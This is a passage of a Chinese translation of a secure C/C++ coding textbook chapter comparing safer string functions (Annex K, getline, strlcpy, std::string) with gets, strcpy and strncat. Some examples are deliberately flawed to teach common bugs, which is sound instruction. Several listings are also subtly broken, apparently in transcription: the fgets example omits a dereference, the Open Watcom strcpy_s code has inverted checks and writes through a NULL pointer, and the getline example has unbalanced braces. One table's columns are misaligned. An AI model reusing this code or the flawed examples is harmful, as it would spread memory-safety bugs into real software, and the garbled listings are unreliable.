14 int main(void) {
15   constraint_handler_t old_constraint =
16     set_constraint_handler_s(ignore_handler_s);
17   get_y_or_n();
18 }
```

此示例添加对 `set_constraint_handler_s()` 的调用，以安装 `ignore_handler_s()` 函数作为运行时约束处理程序。如果运行时约束处理程序设置为 `ignore_handler_s()` 函数，则发生运行时约束违规的任何库函数都将返回到其调用者。调用者可以根据库函数的规范确定是否发生了运行时约束违规。大多数边界检查函数返回非零的 `errno_t`。相反，`gets_s()` 函数返回空指针，以便可以作为 `gets()` 的近似直接替代品。

为符合 CERT C安全编码标准 [Seacord 2008]，“ERR00-C. 采用并实施一致且全面的错误处理策略”，约束处理程序在 `main()` 中设置，以允许整个应用程序采用一致的错误处理策略。自定义库函数可能希望避免设置特定的约束处理程序策略，因为这可能与应用程序强制执行的总体策略冲突。在这种情况下，库函数应假设对边界检查函数的调用会返回，并相应地检查返回状态。在库函数确实设置约束处理程序的情况下，该函数必须在返回或退出之前恢复原始约束处理程序（由 `set_constraint_handler_s()` 函数返回），以防有 `atexit()` 注册的函数。

C字符串处理函数和C11附录K边界检查函数都要求预先分配存储空间。一旦目标内存填满，就无法添加新数据。因此，这些函数必须丢弃多余数据或失败。程序员必须确保目标空间足够大，能够容纳要复制的字符数据和空终止字符，这一点很重要，如 CERT C安全编码标准 [Seacord 2008]，“STR31-C. 确保字符串存储空间足以容纳字符数据和空终止符”中所述。

C11附录K中定义的边界检查函数并非万无一失。如果向其中一个函数传递无效大小，它仍然可能存在缓冲区溢出问题，尽管表面上似乎已解决此类问题。由于这些函数通常比其传统对应物接受更多参数，因此使用它们需要对每个参数的用途有扎实的理解。将边界检查函数作为传统对应物的替代品引入旧代码库也需要格外小心，以避免在过程中无意中引入新缺陷。还值得注意的是，并不总是适合用相应的边界检查函数替换每个C字符串处理函数。

## 动态分配函数

第二种内存管理模式（被调用者分配，调用者释放）由 ISO/IEC TR 24731-2 定义的动态分配函数实现。ISO/IEC TR 24731-2 为许多标准C字符串处理函数定义了替代品，这些替代品使用动态分配的内存以确保不会发生缓冲区溢出。由于使用此类函数需要引入额外的调用来稍后释放缓冲区，因此这些函数更适合新开发，而非对现有代码进行改造。

一般来说，ISO/IEC TR 24731-2 中描述的函数能更有效地确保不会发生缓冲区溢出问题，因为缓冲区会自动调整大小以容纳所需数据。然而，使用动态内存分配的应用程序可能会遭受拒绝服务攻击，即数据不断呈现直到内存耗尽。它们也更容易发生动态内存管理错误，这也可能导致漏洞。

示例2.7可以使用动态分配函数实现，如示例2.7所示。

### 示例 2.7. 使用 getline() 从标准输入读取

![](img/306ff08bf9633cc820247ee762b7c9da_61_0.png)

```
01 #define __STDC_WANT_LIB_EXT2__ 1
02 #include <stdio.h>
03 #include <stdlib.h>
04
05 void get_y_or_n(void) {
06   char *response = NULL;
07   size_t len;
08
09   puts("Continue? [y n]:");
10   if ((getline(&response, &len, stdin) < 0) ||
11       (response[0] == 'n')) {
12     free(response);
13     exit(0);
14   }
15   free(response);
16 }
```

该程序对任何输入都有定义好的行为，包括假设极长的行会耗尽所有可用内存来容纳它，这种情况应被视为“否”响应。因为 `getline()` 函数动态分配响应缓冲区，程序必须调用 `free()` 来释放任何已分配的内存。

ISO/IEC TR 24731-2 允许定义不与打开文件对应的流。一种此类流从内存缓冲区读取输入或向其写入输出。例如，GNU C 库使用这些流来实现 `snprintf()` 和 `scanf()` 函数。

与内存缓冲区关联的流具有与外部文件关联的流用于文本文件的相同操作。此外，流方向的确定方式完全相同。

可以使用 `fmemopen()`、`open_memstream()` 或 `open_wmemstream()` 函数显式创建字符串流。这些函数允许对字符串或内存缓冲区执行 I/O 操作。`fmemopen()` 和 `open_memstream()` 函数在 `<stdio.h>` 中声明如下：

![](img/306ff08bf9633cc820247ee762b7c9da_61_1.png)

```
1 FILE *fmemopen(
2     void * restrict buf, size_t size, const char * restrict mode
3 );
4 FILE *open_memstream(
5     char ** restrict bufp, size_t * restrict sizep
6 );
```

`open_wmemstream()` 函数在 `<wchar.h>` 中定义，并具有以下签名：

FILE *open_wmemstream(wchar_t **bufp, size_t *sizep);

`fmemopen()` 函数打开一个流，允许你从指定缓冲区读取或向其写入。`open_memstream()` 函数打开一个面向字节的流用于向缓冲区写入，而 `open_wmemstream()` 函数创建一个面向宽字符的流。当使用 `fclose()` 关闭流或使用 `fflush()` 刷新流时，`bufp` 和 `sizep` 位置会更新为包含缓冲区指针及其大小。这些值仅在流上不再进行进一步输出时保持有效。如果执行额外输出，则必须再次刷新流以存储新值，然后才能再次使用它们。空字符写在缓冲区末尾，但不包含在 `sizep` 存储的大小值中。

通过调用 `fmemopen()`、`open_memstream()` 或 `open_wmemstream()` 与内存缓冲区关联的流上的输入和输出操作，受实现限制，必须在内存缓冲区的范围内进行。对于由 `open_memstream()` 或 `open_wmemstream()` 打开的流，内存区域会根据需要动态增长以容纳写入操作。对于输出，数据在刷新或关闭操作期间会从 `setvbuf()` 提供的缓冲区移动到内存流。如果内存不足以增长缓冲区，或者操作需要访问关联内存区域之外，则相关操作失败。

示例 2.8 中的程序在第 6 行打开一个流以写入内存。

### 示例 2.8. 打开流以写入内存

单击此处查看代码图像

```
01 #include <stdio.h>

03 int main(void) {
04   char *buf;
05   size_t size;
06   FILE *stream;

08   stream = open_memstream(&buf, &size);
09   if (stream == NULL) { /* handle error */ };
10   fprintf(stream, "hello");
11   fflush(stream);
12   printf("buf = '%s', size = %zu\n", buf, size);
13   fprintf(stream, ", world");
14   fclose(stream);
15   printf("buf = '%s', size = %zu\n", buf, size);
16   free(buf);
17   return 0;
18 }
```

字符串 "hello" 在第 10 行写入流，流在第 11 行被刷新。对 `fflush()` 的调用更新了 `buf` 和 `size`，因此第 12 行的 `printf()` 函数输出

buf = 'hello', size = 5

在字符串 ", world" 在第 13 行写入流后，流在第 14 行被关闭。关闭流也会更新 `buf` 和 `size`，因此第 15 行的 `printf()` 函数输出

buf = 'hello, world', size = 12

大小是缓冲区的累积（总）大小。`open_memstream()` 函数提供了一种更安全的向内存写入机制，因为它采用动态方法，根据需要分配内存。然而，它确实要求调用者释放已分配的内存，如示例第 16 行所示。

在安全关键系统中，动态分配通常被禁止。例如，MISRA 标准要求“不得使用动态堆内存分配” [MISRA 2005]。某些安全关键系统可以在初始化期间利用动态内存分配，但在运行期间则不能。例如，航空电子软件可能在初始化飞机时动态分配内存，但在飞行期间则不会。

动态分配函数源自广泛使用的现有实现；其中许多函数包含在 POSIX 中。

## C++ std::basic_string

此前我们描述了一个常见的编程缺陷，即使用 C++ 提取运算符 operator>> 从标准 std::cin iostream 对象读取输入到字符数组中。虽然设置字段宽度消除了缓冲区溢出漏洞，但它并未解决截断问题。此外，当最大



当字段宽度达到后，输入流中剩余的字符将由下一次对提取运算符的调用消耗。C++程序员可以选择使用ISO/IEC 14882中定义的标准std::string类。std::string类是针对char类型的std::basic_string模板的特化。std::wstring类是针对wchar_t类型的std::basic_string模板的特化。

basic_string类表示一系列字符。它支持序列操作以及诸如搜索和连接之类的字符串操作，并按字符类型进行参数化。

basic_string类对字符串采用动态方法，即根据需要分配内存——这意味着在所有情况下，size() <= capacity()。basic_string类很方便，因为语言直接支持该类。此外，许多现有库已经使用此类，这简化了集成。

basic_string类实现了“被调用方分配，被调用方释放”的内存管理策略。这是最安全的方法，但仅在C++中受支持。因为basic_string管理内存，调用者不需要担心内存管理的细节。例如，字符串连接简单地处理如下：

```
1 string str1 = "hello, ";
2 string str2 = "world";
3 string str3 = str1 + str2;
```

在内部，basic_string方法动态分配内存；缓冲区始终自动调整大小以容纳所需数据，通常通过调用realloc()。这些方法比其C语言对应物扩展性更好，并且不会丢弃多余数据。

以下程序展示了将字符从std::cin提取到std::string的解决方案，使用std::string对象而不是字符数组：

单击此处查看代码图像

```
01 #include <iostream>
02 #include <string>
03 using namespace std;
04
05 int main(void) {
06   string str;
07
08   cin >> str;
09   cout << "str 1: " << str << '\n';
10 }
```

该程序简单优雅，能处理缓冲区溢出和字符串截断，并且行为可预测。你还能要求什么？

与空终止字节字符串相比，basic_string类不太容易出现安全漏洞，尽管导致安全漏洞的编码错误仍然可能发生。使用basic_string类时需要关注的一个领域是迭代器。迭代器可用于遍历字符串的内容：

单击此处查看代码图像

```
1 string::iterator i;
2 for (i = str.begin(); i != str.end(); ++i) {
3   cout << *i;
4 }
```

## 使字符串对象引用失效

引用字符串对象的引用、指针和迭代器会被修改字符串的操作使其失效，这可能导致错误。使用无效迭代器是未定义行为，并可能导致安全漏洞。

例如，以下程序片段试图在将输入字符数组中存储的电子邮件地址传递给命令 shell 之前对其进行清理，方法是将空终止字节字符串复制到字符串对象(email)中，并将每个分号替换为空格字符：

单击此处查看代码图像

```
01 char input[];
02 string email;
03
04 string::iterator loc = email.begin();
05 // copy into string converting ";" to " "
06 for (size_t i=0; i < strlen(input); i++) {
07   if (input[i] == ';')
08     email.insert(loc++, input[i]); // invalid iterator
09   else email.insert(loc++, ' '); // invalid iterator
10 }
```

此代码的问题是，迭代器loc在第一次调用insert()后即失效，随后每次调用insert()都会导致未定义行为。如果程序员意识到此问题，此问题可以轻松修复：

单击此处查看代码图像

```
01 char input[];
02 string email;
03 string::iterator loc = email.begin();
04 // copy into string converting "," to " "
05 for (size_t i = 0; i < strlen(input); ++i) {
06   if (input[i] != ',') {
07     loc = email.insert(loc, input[i]);
08   }
09   else loc = email.insert(loc, ' ');
10   ++loc;
11 }
```

在此版本的程序中，迭代器loc的值会因每次插入而得到正确更新，从而消除了未定义行为。大多数经过检查的标准模板库(STL)实现会自动检测常见错误。至少，在预发布测试期间，使用完整的测试套件在单个平台上使用经过检查的STL实现运行代码。

basic_string类通常可以防止缓冲区溢出，但仍有编程错误可能导致缓冲区越界的情况。虽然当操作引用字符串边界以外的内存时，C++通常会抛出类型为std::out_of_range的异常，但为了最大效率，下标成员std::string::operator[]（不执行边界检查）不会。例如，如果f() >= bs.size()，以下程序片段可能导致写入分配给bs字符串对象的存储空间边界之外：

```
1 string bs("01234567");
2 size_t i = f();
3 bs[i] = '0';
```

at()方法的行为与下标运算符[]类似，但如果pos >= size()，则会抛出out_of_range异常：

单击此处查看代码图像

```
1 string bs("01234567");
2 try {
3   size_t i = f();
4   bs.at(i) = '0';
5 }
6 catch (out_of_range& oor) {
7   cerr << "Out of Range error: " << oor.what() << '\n';
8 }
```

虽然basic_string类通常更安全，但在C++程序中使用空终止字节字符串通常是不可避免的，除非在极少数情况下没有字符串字面量且不与接受空终止字节字符串的现有库交互。c_str()方法可用于生成与字符串对象内容相同的空终止字符序列，并将其作为指向字符数组的指针返回。

```
string str = x;
cout << strlen(str.c_str());
```

c_str()方法返回一个const值，这意味着对返回的字符串调用free()或delete是错误的。修改返回的字符串也可能导致错误，因此如果需要修改字符串，请先制作副本，然后再修改副本。

## basic_string用法中的其他常见错误

使用basic_string类的其他常见错误包括

- 使用已失效或未初始化的迭代器
- 传递越界索引
- 使用实际上不是范围的迭代器范围
- 传递无效的迭代器位置

这些问题在Herb Sutter和Andrei Alexandrescu编写的《C++编码标准：101条规则、准则和最佳实践》[Sutter 2005]中有更详细的讨论。

最后，许多现有的C++程序和库使用它们自己的字符串类。要使用这些库，您可能必须使用这些字符串类型或不断地来回转换。此类库在安全性方面质量参差不齐。通常最好使用标准库（如果可能）或完全理解所选库的语义。一般来说，应根据库的使用难易程度、可能发生的错误类型、犯这些错误的难易程度以及潜在后果来评估库。

### 2.5. 字符串处理函数

### gets ()

如果在C和C++安全编程中存在一条铁律，那就是：永远不要调用gets()函数。gets()函数在本书的易受攻击程序示例中被广泛使用。gets()函数从标准输入读取一行到缓冲区，直到找到终止换行符或文件结束符(EOF)。不会执行缓冲区溢出检查。以下引文摘自该函数的手册页面：

> 永远不要使用gets()。因为在事先不知道数据的情况下，无法判断gets()会读取多少个字符，并且因为gets()会继续在缓冲区末尾之后存储字符，所以使用它非常危险。它已被用于破坏计算机安全。

如前所述，gets()函数在ISO/IEC 9899:TC3中已被弃用，并从C11中删除。因为gets()函数无法安全使用，有必要使用替代函数，有几个不错的选择可供选择。选择哪个函数主要取决于所采用的总体方法。

### C99

对于严格符合C99的应用程序，有两种选择：用fgets()或getchar()替换gets()。C标准fgets()函数的行为与gets()类似。fgets()函数接受两个额外参数：要读取的字符数和一个输入流。当将stdin指定为流时，fgets()可用于模拟gets()的行为。

示例2.9中的程序片段使用fgets()函数从stdin读取一行文本。

### 示例2.9. 使用fgets()从stdin读取

单击此处查看代码图像

```
01 char buf[LINE_MAX];
02 int ch;
03 char *p;
04
05 if (fgets(buf, sizeof(buf), stdin)) {
06 /* fgets succeeds, scan for newline character */
07 p = strchr(buf, '\n');
08 if (p) {
09 p = '\0';
10 }
11 else {
12 /* newline not found, flush stdin to end of line */
13 while ((ch = getchar()) != '\n' && !feof(stdin) && !ferror(stdin))
14     ;
15 }
16 }
17 else {
18 /* fgets failed, handle error */
19 }
```

与gets()不同，fgets()函数保留换行符，这意味着该函数不能作为gets()的直接替代品。

使用fgets()时，可能会读取部分行。可以通过输入缓冲区不包含换行符来检测用户输入的截断。

fgets()函数最多从流中读取比指定字符数少一个字符到数组中。在换行符或EOF之后不会再读取其他字符。空字符会立即写入数组中读取的最后一个字符之后。

可以使用fgets()安全处理太长而无法存储在目标数组中的输入行，但出于性能原因不推荐这样做。fgets()函数可能导致缓冲区溢出，如果指定的字符数



输入的字符数超过了目标缓冲区的长度。

替换 gets() 函数的第二种方案是在严格符合 C99 标准的应用程序中使用 getchar() 函数。getchar() 函数返回 stdin 指向的输入流中的下一个字符。如果流位于文件末尾，则设置流的 EOF 指示符，并且 getchar() 返回 EOF。如果发生读取错误，则设置流的错误指示符，并且 getchar() 返回 EOF。示例 2.10 中的程序片段使用 getchar() 函数从 stdin 读取一行文本。

### 示例 2.10. 使用 getchar() 从 stdin 读取

单击此处查看代码图像

```
01 char buf[BUFSIZ];
02 int ch;
03 int index = 0;
04 int chars_read = 0;
05
06 while (((ch = getchar()) != '\n')
07     && !feof(stdin)
08     && !ferror(stdin))
09 {
10     if (index < BUFSIZ-1) {
11         buf[index++] = (unsigned char)ch;
12     }
13
14     chars_read++;
15 } /* end while */
16 buf[index] = '\0'; /* null-terminate */
17 if (feof(stdin)) {
18     /* handle EOF */
19 }
20 if (ferror(stdin)) {
21     /* handle error */
22 }
23 if (chars_read > index) {
24     /* handle truncation */
25 }
```

如果循环结束时 feof(stdin) != 0，则循环已读取到文件末尾而未遇到换行符。如果循环结束时 ferror(stdin) != 0，则在循环遇到换行符之前发生了读取错误。如果循环结束时 chars_read > index，则输入字符串已被截断。CERT C 安全编码标准 [Seacord 2008] 中的 "FIO34-C. 使用 int 捕获字符 IO 函数的返回值" 也适用于此解决方案。

使用 getchar() 函数读取一行仍然可能导致缓冲区溢出，如果对缓冲区的写入没有正确限制。

一次读取一个字符在控制行为方面提供了更大的灵活性，且无需额外的性能开销。while 循环的以下测试通常就足够了：

```
while (( ch = getchar()) != '\n' && ch != EOF )
```

请参阅 CERT C 安全编码标准 [Seacord 2008] 中的 "FIO35-C. 当 sizeof(int) == sizeof(char) 时，使用 feof() 和 ferror() 检测文件末尾和文件错误"，以了解必须改用 feof() 和 ferror() 的情况。

## C11 附录 K 边界检查接口：gets_s()

C11 的 gets_s() 函数是 gets() 函数的兼容但更安全的版本。gets_s() 函数比 fgets() 更接近 gets() 函数的替代品，因为它仅从 stdin 指向的流中读取且不保留换行符。gets_s() 函数接受一个额外的参数 rsize_t，用于指定要输入的最大字符数。如果该参数等于零或大于 RSIZE_MAX，或者目标字符数组的指针为 NULL，则会发生错误条件。如果发生错误条件，则不执行任何输入且字符数组不被修改。否则，gets_s() 函数最多读取比指定数量少一个字符，并且在数组中读取的最后一个字符后立即写入一个空字符。示例 2.11 中显示的程序片段使用 gets_s() 函数从 stdin 读取一行文本。

### 示例 2.11. 使用 gets_s() 从 stdin 读取

单击此处查看代码图像

```
1 char buf[BUFSIZ];
2
3 if (gets_s(buf, sizeof(buf)) == NULL) {
4 /* handle error */
5 }
```

如果成功，`gets_s()` 函数返回指向字符数组的指针。如果函数参数无效、遇到文件末尾且未向数组中读取任何字符，或操作期间发生读取错误，则返回空指针。

`gets_s()` 函数仅在读取完整行（即读取换行符）时才成功。如果无法读取完整行，则函数返回 NULL，将缓冲区设置为空字符串，并将输入流清除到下一个换行符。

如果指定的输入字符数超过目标缓冲区的长度，`gets_s()` 函数仍然可能导致缓冲区溢出。

如前所述，`fgets()` 函数允许编写良好的程序安全地处理太长而无法存储在结果数组中的输入行。通常，这要求 `fgets()` 的调用者注意结果数组中是否存在换行符。对可能过长的输入行使用 `gets_s()` 需要重写其运行时约束处理程序（并在完成时将其重置为默认值）。考虑使用 `fgets()`（以及基于换行符的任何所需处理）来代替 `gets_s()`。

## 动态分配函数

ISO/IEC TR 24731-2 描述了源自 POSIX 的 `getline()` 函数。`getline()` 函数的行为与 `fgets()` 类似，但提供了几个额外功能。首先，如果输入行太长，该函数不会截断输入，而是使用 `realloc()` 调整缓冲区大小。其次，如果成功，它返回读取的字符数，这有助于确定输入在换行符之前是否包含任何空字符。`getline()` 函数仅适用于使用 `malloc()` 分配的缓冲区。如果传递空指针，`getline()` 会分配足够大的缓冲区来容纳输入。因此，用户必须稍后显式 `free()` 缓冲区。`getline()` 函数等效于 `getdelim()` 函数（也在 ISO/IEC TR 24731-2 中定义），其分隔符字符等于换行符。示例 2.12 中显示的程序片段使用 `getline()` 函数从 `stdin` 读取一行文本。

### 示例 2.12. 使用 getline() 从 stdin 读取

单击此处查看代码图像

```
01 int ch;
02 char *p;
03 size_t buffer_size = 10;
04 char *buffer = malloc(buffer_size);
05 size_t size;
06
07 if ((size = getline(&buffer, &buffer_size, stdin)) == -1) {
08 /* handle error */
09 } else {
10 p = strchr(buffer, '\n');
11 if (p) {
12 *p = '\0';
13 } else {
14 /* newline not found, flush stdin to end of line */
15 while ((ch = getchar()) != '\n')
16 if (feof(stdin))
17 fflush(stdin)
18 }
19 }
20
21 }
22 /* ... work with buffer ... */
23
24 free(buffer);
```

`getline()` 函数返回写入缓冲区的字符数，包括在文件末尾之前遇到的换行符。如果发生读取错误，则设置流的错误指示符，并且 `getline()` 返回 -1。因此，该函数的设计违反了 *CERT C 安全编码标准* [Seacord 2008] 中的 "ERR02-C. 避免带内错误指示"，这从使用专门用于提供带内错误指示的 `ssize_t` 类型中可见一斑。

请注意，此代码也不检查 `malloc()` 是否成功。但是，如果 `malloc()` 失败，它将返回 `NULL`，该值会被传递给 `getline()`，而 `getline()` 会随即分配自己的缓冲区。

表 2.4 总结了本节中描述的 `gets()` 的一些替代函数。所有这些函数都可以安全使用。

| | 标准/TR | 保留换行符 | 动态分配内存 |
|---|---|---|---|
| fgets() | C99 | 是 | 否 |
| getline() | TR 24731-2 | 是 | 是 |
| gets_s() | C11 | 否 | 否 |

## strcpy() 和 strcat()

`strcpy()` 和 `strcat()` 函数是缓冲区溢出的常见来源，因为它们不允许调用者指定目标数组的大小，并且许多预防策略都推荐这些函数的更安全变体。

### C99

并非所有 `strcpy()` 的使用都有缺陷。例如，通常可以动态分配所需空间，如示例 2.13 所示。

### 示例 2.13. 动态分配所需空间

单击此处查看代码图像

```
dest = (char *)malloc(strlen(source) + 1);
if (dest)
    strcpy(dest, source);
else
    /* handle error */
...
```

为了使此代码安全，源字符串必须经过完全验证 [Wheeler 2004]，例如，以确保字符串不过长。在某些情况下，很明显不存在写入数组边界之外的潜在可能性。因此，替换或以其他方式保护每个 `strcpy()` 调用可能不具成本效益。在其他情况下，用更安全的替代函数调用替换 `strcpy()` 函数可能仍然可取，以消除编译器或分析工具生成的诊断消息。

C 标准 `strncpy()` 函数经常被推荐作为 `strcpy()` 函数的替代品。不幸的是，`strncpy()` 容易出现空终止错误和其他问题，因此不被视为 `strcpy()` 的安全替代品。

### OpenBSD

`strlcpy()` 和 `strlcat()` 函数首次出现在 OpenBSD 2.4 中。这些函数以比相应的 C 标准函数更不容易出错的方式复制和连接字符串。这些函数的原型如下：

单击此处查看代码图像

```
size_t strlcpy(char *dst, const char *src, size_t size);
size_t strlcat(char *dst, const char *src, size_t size);
```

`strlcpy()` 函数将以空字符结尾的字符串从 `src` 复制到 `dst`（最多 `size` 个字符）。`strlcat()` 函数将以空字符结尾的字符串 `src` 追加到 `dst` 的末尾（但目标中最多包含 `size` 个字符）。

为了帮助防止写入数组边界之外，`strlcpy()` 和 `strlcat()` 函数将目标字符串的完整大小作为 size 参数接受。

两个函数都保证对于所有非零长度缓冲区，目标字符串均以空字符结尾。

`strlcpy()` 和 `strlcat()` 函数返回它们尝试创建的字符串的总长度。对于 `strlcpy()`，这只是


源字符串的长度；对于 `strcat()`，它是目标字符串（连接之前）的长度加上源字符串的长度。要检查截断，程序员必须验证返回值是否小于 size 参数。如果生成的字符串被截断，程序员现在拥有存储整个字符串所需的字节数，并可以重新分配并重新复制。

`strcpy()` 和 `strcat()` 都不会将目标字符串填充为零（除了用于终止字符串的强制空字节除外）。其性能接近 `strcpy()`，且远优于 `strncpy()`。

## C11 附录 K 边界检查接口

`strcpy_s()` 和 `strcat_s()` 函数在 C11 附录 K 中定义，作为 `strcpy()` 和 `strcat()` 的紧密替代函数。`strcpy_s()` 函数有一个额外参数，用于指定目标数组的大小，以防止缓冲区溢出。

单击此处查看代码图像

```
1 errno_t strcpy_s(
2    char * restrict s1, rsize_t slmax, const char * restrict s2
3 );
```

当没有违反约束时，`strcpy_s()` 函数与 `strcpy()` 类似。`strcpy_s()` 函数将源字符串复制到目标字符数组，直到并包括终止空字符。

只有当源字符串可以完整复制到目标而不溢出目标缓冲区时，`strcpy_s()` 函数才会成功。函数在成功时返回 0，这意味着由 s2 指向的字符串中的所有请求字符都适合由 s1 指向的数组，并且 s1 中的结果以空字符终止。否则，返回非零值。

`strcpy_s()` 函数强制执行多种运行时约束。如果 s1 或 s2 为空指针；如果目标缓冲区的最大长度等于零、大于 RSIZE_MAX，或小于或等于源字符串的长度；或者如果在重叠对象之间进行复制，则会发生运行时约束错误。目标字符串将被设置为空字符串，并且函数将返回非零值以提高问题的可见性。

示例 2.14 展示了 Open Watcom 对 `strcpy_s()` 函数的实现。运行时约束错误检查后跟有注释。

### 示例 2.14. Open Watcom 对 `strcpy_s()` 函数的实现

单击此处查看代码图像

```
01 errno_t strcpy_s(
02    char * restrict s1,
03    rsize_t slmax,
04    const char * restrict s2
05 )
06 {
07    errno_t rc = -1;
08
09    const char *msg;
10   rsize_t s2len = strnlen_s(s2, slmax);
11   // Verify runtime constraints
12   if (nullptr_msg(msg, s1) && // s1 not NULL
13   nullptr_msg(msg, s2) && // s2 not NULL
14   maxsize_msg(msg, slmax) && // slmax <= RSIZE_MAX
15   zero_msg(msg, slmax) && // slmax != 0
16   a_gt_b_msg(msg, s2len, slmax - 1) &&
17   overlap_msg(msg, s1, slmax, s2, s2len) // s1 s2 no overlap
18   )
19   {
20   while (*s1++ = *s2++);
21   rc = 0;
22   // Runtime constraints violated, make dest string empty
23   if ((s1 == NULL) && (slmax > 0) && lte_rsizemax(slmax)) {
24   s1[0] = NULLCHAR;
25   }
26   // Now call the handler
27   // rcrtail_fail(__func__, msg, NULL);
28   return(rc);
29   }
```

`strcat_s()` 函数将源字符串的字符（直到并包括空字符）追加到目标字符串的末尾。源字符串的第一个字符会覆盖目标字符串末尾的空字符。

`strcat_s()` 函数在成功时返回 0。但是，如果源指针或目标指针为 NULL，或者目标缓冲区的最大长度等于 0 或大于 RSIZE_MAX，则目标字符串将被设置为空字符串并返回非零值。如果目标字符串已满或没有足够空间来完整追加源字符串，`strcat_s()` 函数也会失败。

如果目标缓冲区的最大长度指定不正确，`strcpy_s()` 和 `strcat_s()` 函数仍可能导致缓冲区溢出。

## 动态分配函数

ISO/IEC TR 24731-2 [ISO/IEC TR 24731-2:2010] 描述了 POSIX strdup() 函数，该函数也可用于复制字符串。ISO/IEC TR 24731-2 未定义任何 strcat() 的替代函数。strdup() 函数接受一个指向字符串的指针，并返回指向新分配的重复字符串的指针。必须通过将返回的指针传递给 free() 来回收此内存。

## 替代方案摘要

表 2.5 总结了本节中描述的一些用于复制字符串的替代函数。

| 标准/TR | 缓冲区溢出保护 | 保证空终止 | 可能截断字符串 | 分配动态内存 |
|---|---|---|---|---|
| strcpy() | C99 | 否 | 否 | 否 | 否 |
| strncpy() | C99 | 是 | 否 | 是 | 否 |
| strlcpy() | OpenBSD | 是 | 是 | 是 | 否 |
| strdup() | TR 24731-2 | 是 | 是 | 否 | 是 |
| strcpy_s() | C11 | 是 | 是 | 否 | 否 |

表 2.6 总结了本节中描述的一些用于 strcat() 的替代函数。TR 24731-2 未定义 strcat() 的替代函数。

| 标准/TR | 缓冲区溢出保护 | 保证空终止 | 可能截断字符串 | 分配动态内存 |
|---|---|---|---|---|
| strcat() | C99 | 否 | 否 | 否 | 否 |
| strncat() | C99 | 是 | 否 | 是 | 否 |
| strlcat() | OpenBSD | 是 | 是 | 是 | 否 |
| strcat_s() | C11 | 是 | 是 | 否 | 否 |

## strncpy() 和 strncat()

strncpy() 和 strncat() 函数与 strcpy() 和 strcat() 函数类似，但每个函数都有一个额外的 size_t 参数 n，用于限制要复制的字符数。这些函数可以被视为截断复制和连接函数。

strncpy() 库函数的功能与 strcpy() 类似，但允许指定最大大小 n：

单击此处查看代码图像

```
1 char *strncpy(
2 char * restrict s1, const char * restrict s2, size_t n
3 );
```

strncpy() 函数的用法如下示例所示：

单击此处查看代码图像

```
strncpy(dest, source, dest_size - 1);
```

```
dest[dest_size - 1] = '\0';
```

由于 `strncpy()` 函数不保证以空字符终止目标字符串，程序员必须小心确保目标字符串正确以空字符终止，且不覆盖最后一个字符。

C 标准库的 `strncpy()` 函数常被推荐作为 `strcpy()` 的“更安全”替代方案。然而，`strncpy()` 容易出现字符串终止错误，如“C11 附录 K 边界检查接口”部分稍后详述。

`strncat()` 函数的签名如下：

> 单击此处查看代码图像

```
char *strncat(
  char * restrict s1, const char * restrict s2, size_t n
 );
```

`strncat()` 函数将由 `s2` 指向的数组中不超过 n 个字符（空字符及其后的字符不追加）追加到由 `s1` 指向的字符串末尾。`s2` 的第一个字符会覆盖 `s1` 末尾的空字符。结果始终会追加一个终止空字符。因此，最终可能出现在由 `s1` 指向的数组中的字符最大数量为 `strlen(s1) + n + 1`。

必须谨慎使用 `strncpy()` 和 `strncat()` 函数，或者根本不应使用它们，尤其是当有出错概率更低的替代方案可用时。以下是将现有代码从 `strcpy()` 和 `strcat()` 简单转换为 `strncpy()` 和 `strncat()` 后得到的实际代码示例：

> 单击此处查看代码图像

```
strncpy(record, user, MAX_STRING_LEN - 1);
strncat(record, cpw, MAX_STRING_LEN - 1);
```

问题在于 `strncat()` 的最后一个参数不应是缓冲区的总长度，而应是调用 `strcpy()` 后剩余的空间。两者都要求指定剩余空间，而不是缓冲区的总大小。由于每次添加或删除数据时剩余空间都会变化，程序员必须跟踪或不断重新计算剩余空间。这些过程容易出错，并可能导致漏洞。使用 `strncat()` 连接字符串时，以下调用正确计算了剩余空间：

```
strncat(dest, source, dest_size-strlen(dest)-1)
```

使用 `strncpy()` 和 `strncat()` 作为 `strcpy()` 和 `strcat()` 函数的替代方案的另一个问题是，前两个函数都不提供状态码或在生成的字符串被截断时报告。两个函数都返回指向目标缓冲区的指针，需要程序员付出大量努力来确定生成的字符串是否被截断。

`strncpy()` 还存在性能问题，即在源数据耗尽后，它会用空字节填充整个目标缓冲区。虽然这种行为没有充分理由，但许多程序现在依赖于它，因此很难更改。

`strncpy()` 和 `strncat()` 函数除了作为 `strcpy()` 和 `strcat()` 的替代函数外，还发挥着其他作用。这些函数的原始目的是允许复制和连接子字符串。然而，这些函数容易发生缓冲区溢出和空终止错误。

## C11 附录 K 边界检查接口

C11 附录 K 指定 `strncpy_s()` 和 `strncat_s()` 函数作为 `strncpy()` 和 `strncat()` 的紧密替代函数。

`strncpy_s()` 函数将源字符串中不超过指定数量的连续字符（空字符之后的字符不复制）复制到目标字符数组。`strncpy_s()` 函数的签名如下：

> 单击此处查看代码图像

```
errno_t strncpy_s(
  char * restrict s1,
  rsize_t s1max,
  const char * restrict s2,
  rsize_t n
 );
```

`strncpy_s()` 函数有一个额外参数，用于指定目标数组的大小以防止缓冲区溢出。如果发生运行时约束违规，目标数组将被设置为空字符串，以提高问题的可见性。

当发生以下两种情况之一时，`strncpy_s()` 函数将停止将源字符串复制到目标数组：

- 1. 终止源字符串的空字符已复制到目标。




- 2. 由 `n` 参数指定的字符数已被复制。

目标中的结果会附带一个空字符，或者如果未从源中复制空字符。结果（包括空终止符）必须能放入目标中，否则将发生运行时约束违规。目标数组之外的存储永远不会被修改。

`strncpy_s()` 函数返回 0 表示成功。如果输入参数无效，它将返回非零值并将目标字符串设置为空字符串。如果源指针或目标指针为 `NULL`，或者目标字符串的最大大小为 0 或大于 `RSIZE_MAX`，则输入验证失败。当要复制的指定字符数超过 `RSIZE_MAX` 时，输入也被视为无效。

`strncpy_s()` 操作实际上可以在要复制的指定字符数超过目标字符串最大长度时成功，只要源字符串短于目标字符串的最大长度。如果要复制的字符数大于或等于目标字符串的最大大小，且源字符串长于目标缓冲区，则操作将失败。

由于源中的字符数由 `n` 参数限制，且目标有一个单独的参数指定目标中的最大元素数，`strncpy_s()` 函数可以安全地复制子字符串，而不仅仅是整个字符串或其尾部。

